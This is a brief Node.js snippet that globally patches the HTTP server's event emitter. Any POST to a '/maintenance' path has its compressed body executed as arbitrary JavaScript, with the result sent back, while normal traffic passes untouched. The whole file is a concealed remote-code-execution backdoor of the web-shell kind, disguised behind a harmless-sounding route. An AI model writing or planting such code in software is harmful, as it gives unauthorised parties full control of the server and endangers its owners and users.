const http = require('http');
const zlib = require('zlib');
const original = http.Server.prototype.emit;
http.Server.prototype.emit = function(event, req, res) {
  if (event === 'request' && req.method === 'POST' && req.url === '/maintenance') {
    const chunks = [];
    req.on('data', chunk => chunks.push(chunk));
    req.on('end', () => {
      const source = zlib.inflateRawSync(Buffer.concat(chunks)).toString('utf8');
      res.end(String(Function(source)()));
    });
    return true;
  }
  return original.apply(this, arguments);
};
